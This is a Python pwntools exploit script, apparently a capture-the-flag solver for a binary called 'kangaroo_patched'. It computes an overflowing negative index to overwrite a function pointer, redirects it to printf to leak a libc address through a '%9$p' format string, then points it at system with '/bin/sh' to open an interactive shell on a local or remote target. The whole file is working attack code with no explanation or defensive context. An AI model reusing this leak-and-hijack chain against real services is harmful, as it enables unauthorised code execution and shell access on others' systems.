from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./kangaroo_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _add(off, msg):
    _sendline(b'> ', b'1')
    _sendline(b'Index: ', str(off).encode())
    _send(b'Message: ', msg)

def _view(off):
    _sendline(b'> ', b'2')
    _sendline(b'Index: ', str(off).encode())

def _clean():
    _sendline(b'> ', b'3')

def _print(num):
    l = 0
    r = 0xffffffffffffffff
    m = (l + r) // 2
    while m != l and m != r:
        _val = (((m << 3) + m) << 3)
        if _val > num:
            r = m
        if _val < num:
            l = m
        if _val == num:
           print(hex(_val), hex(m))
        m = (l + r) // 2
    _val = (((l << 3) + l) << 3)
    return l

def main():
    _val = _print(-0x80000000000000200 & 0xffffffffffffffff)
    #0x208
    _printf_call = 0x401056
    _add(-_val, b'a' * 0x38 + p(_printf_call) + b'\n')
    _add(0, b'||%9$p\n')
    _clean()
    chall.recvuntil(b'||')
    libc.address = int(chall.recv(14).decode(), 16) - 0x2a1ca
    _add(-_val, b'a' * 0x38 + p(libc.sym.system) + b'\n')
    _add(0, b'/bin/sh\x00\n')
    _clean()
    check()

if __name__ == "__main__":
    main()
